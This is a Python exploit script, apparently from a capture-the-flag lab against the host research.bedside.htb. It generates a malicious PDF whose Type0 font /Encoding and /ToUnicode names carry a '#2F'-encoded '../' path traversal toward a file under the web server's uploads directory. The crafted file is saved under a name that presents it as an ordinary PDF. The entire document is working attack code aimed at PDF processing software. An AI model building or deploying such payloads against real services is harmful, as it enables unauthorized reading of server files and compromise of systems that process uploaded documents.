cmap_traversal = "../../../../../../../../../../var/www/research.bedside.htb/uploads/canary"

def make_pdf_name(path):
    """PDF Name objects encode / as #2F"""
    return path.replace("/", "#2F")

encoded = make_pdf_name(cmap_traversal)
stream = b"BT /F1 12 Tf 72 720 Td (X) Tj ET"

pdf = f"""%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox [0 0 612 792]
/Resources<</Font<</F1 4 0 R>>>>/Contents 5 0 R>>endobj
4 0 obj<</Type/Font/Subtype/Type0/BaseFont/Evil
/Encoding /{encoded}
/ToUnicode /{encoded}
/DescendantFonts[6 0 R]>>endobj
5 0 obj<</Length {len(stream)}>>
stream
""".encode() + stream + b"""
endstream
endobj
6 0 obj<</Type/Font/Subtype/CIDFontType2/BaseFont/Evil
/CIDSystemInfo<</Registry(Adobe)/Ordering(Identity)/Supplement 0>>
/DW 1000>>endobj
trailer<</Size 7/Root 1 0 R>>
%%EOF"""

with open("for_sure_a_pdf.pdf", "wb") as f:
    f.write(pdf)

print(f"[+] for_sure_a_pdf written")
print(f"[+] CMap traversal: {cmap_traversal}")
print(type(pdf))
print(f"[+] PDF size: {len(pdf)} bytes")
